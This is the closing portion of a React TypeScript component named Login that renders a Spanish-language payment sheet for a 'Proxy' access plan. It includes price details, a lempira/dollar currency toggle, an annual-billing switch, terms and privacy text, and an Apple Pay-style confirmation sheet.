                <div className="flex items-center justify-between border-b border-[#ececec] px-4 py-3">
                  <h2 className="text-[16px] font-semibold text-[#1a1a1a]">
                    {legal === "details" ? "Detalles" : legal === "terms" ? "Condiciones" : "Privacidad"}
                  </h2>
                  <button type="button" onClick={() => setLegal(null)} aria-label="Cerrar"
                    className="flex h-[30px] w-[30px] items-center justify-center rounded-full bg-[#f2f2f2] text-[#6b6b6b] active:bg-[#e6e6e6]">
                    <X className="h-4 w-4" strokeWidth={2.6} />
                  </button>
                </div>

                <div className="overflow-y-auto px-4 py-4">
                  {legal === "details" && (
                    <div className="space-y-4">
                      <div className="rounded-[12px] bg-[#f7f7f7] p-4">
                        <div className="flex items-center justify-between text-[14.5px] text-[#1a1a1a]">
                          <span>Acceso Proxy</span>
                          <span className="tabular-nums">{amountDue}</span>
                        </div>
                        <div className="mt-2 flex items-center justify-between text-[13px] text-[#6b6b6b]">
                          <span>Pago único</span>
                          <span className="tabular-nums">{period}</span>
                        </div>
                      </div>

                      <div>
                        <p className="mb-2 text-[12.5px] font-medium uppercase tracking-[0.03em] text-[#8a8a8a]">Moneda</p>
                        <div className="grid grid-cols-2 gap-2">
                          {(["HNL", "USD"] as const).map((cur) => {
                            const on = currency === cur;
                            return (
                              <button key={cur} type="button" onClick={() => setCurrency(cur)}
                                className={`flex h-[44px] items-center justify-center gap-2 rounded-[10px] text-[15px] ${on ? "border-[1.5px] border-[#14d96b] bg-[#14d96b]/10 text-[#1a1a1a]" : "bg-[#f4f4f4] text-[#1a1a1a]"}`}>
                                <span className="overflow-hidden rounded-[2px] ring-[0.5px] ring-black/20">
                                  <Flag code={cur === "USD" ? "US" : "HN"} />
                                </span>
                                {cur}
                              </button>
                            );
                          })}
                        </div>
                      </div>

                      <div className="flex items-center gap-3 rounded-[12px] bg-[#f7f7f7] px-4 py-3">
                        <div className="min-w-0 flex-1">
                          <p className="text-[14.5px] text-[#1a1a1a]">Ahorra 16% con facturación anual</p>
                          <p className="mt-0.5 text-[12.5px] text-[#6b6b6b]">
                            {monthly}/mes · {currency} {(ANNUAL_PRICE * 12 * (currency === "HNL" ? HNL_RATE : 1)).toFixed(2)} al año
                          </p>
                        </div>
                        <button type="button" role="switch" aria-checked={annual} onClick={() => setAnnual((v) => !v)}
                          className={`relative h-[26px] w-[44px] shrink-0 rounded-full transition-colors duration-200 ${annual ? "bg-[#30d158]" : "bg-[#d0d0d0]"}`}>
                          <span className="absolute top-[2px] h-[22px] w-[22px] rounded-full bg-white transition-[left] duration-200"
                            style={{ left: annual ? "20px" : "2px" }} />
                        </button>
                      </div>

                      <p className="text-[13px] leading-relaxed text-[#6b6b6b]">
                        1 USD = 27.9562 HNL. Los cargos pueden variar según los tipos de cambio del emisor.
                      </p>
                      <p className="text-[13px] leading-relaxed text-[#6b6b6b]">
                        Se hará un cargo de {amountDue} al confirmar. No hay renovación automática.
                      </p>
                    </div>
                  )}

                  {(legal === "terms" || legal === "privacy") && (
                    <div className="space-y-3.5 text-[13.5px] leading-[1.55] text-[#3f3f3f]">
                      <p className="text-[#8a8a8a]">Última actualización: {new Date().toLocaleDateString()}</p>
                      {legal === "terms" ? (
                        <>
                          <p>Al agregar una forma de pago se autoriza a Monite/Proxy a conservar los datos de la tarjeta para las compras realizadas dentro del servicio.</p>
                          <p>El cargo se efectúa únicamente al confirmar la compra. El plan se cobra una sola vez y no se renueva automáticamente.</p>
                          <p>La entrega del servicio es digital e inmediata; el acceso es personal y no transferible.</p>
                          <p>Si el cobro es rechazado, se intentará con la siguiente forma de pago disponible en la cuenta. La tarjeta puede actualizarse o eliminarse en cualquier momento.</p>
                          <p>Los reembolsos se evalúan caso por caso y se procesan al mismo medio de pago utilizado, en un plazo de hasta 10 días hábiles.</p>
                        </>
                      ) : (
                        <>
                          <p>Los datos de la tarjeta y la dirección de facturación se destinan exclusivamente al procesamiento del cobro y a la validación de la operación.</p>
                          <p>La dirección IP permite estimar la ubicación y ajustar la configuración regional de la cuenta.</p>
                          <p>Los datos de la tarjeta se transmiten cifrados mediante TLS y no se almacenan en texto plano.</p>
                          <p>Los datos no se ceden a terceros. Únicamente se comparten con el procesador de pagos y el banco emisor para completar la transacción.</p>
                          <p>El titular puede solicitar la eliminación de sus datos dirigiéndose al soporte.</p>
                        </>
                      )}
                    </div>
                  )}
                </div>

                <div className="border-t border-[#ececec] px-4 py-3">
                  <button type="button" onClick={() => setLegal(null)}
                    className="h-[44px] w-full rounded-[12px] bg-[#f2f2f2] text-[15px] font-semibold text-[#00b95a] active:bg-[#e6e6e6]">
                    Listo
                  </button>
                </div>
              </div>
            </div>
          )}

          {apple && (
            <AppleSheet
              price={amountDue}
              holder={holder || "—"}
              onClose={() => setApple(false)}
              onConfirm={confirmPay}
            />
          )}
        </div>
      )}

      <VideoModal
        open={videoOpen}
        onClose={() => setVideoOpen(false)}
        src={EXAMPLE_VIDEO}
        title={t("demo")}
      />
    </div>
  );
};

export default Login;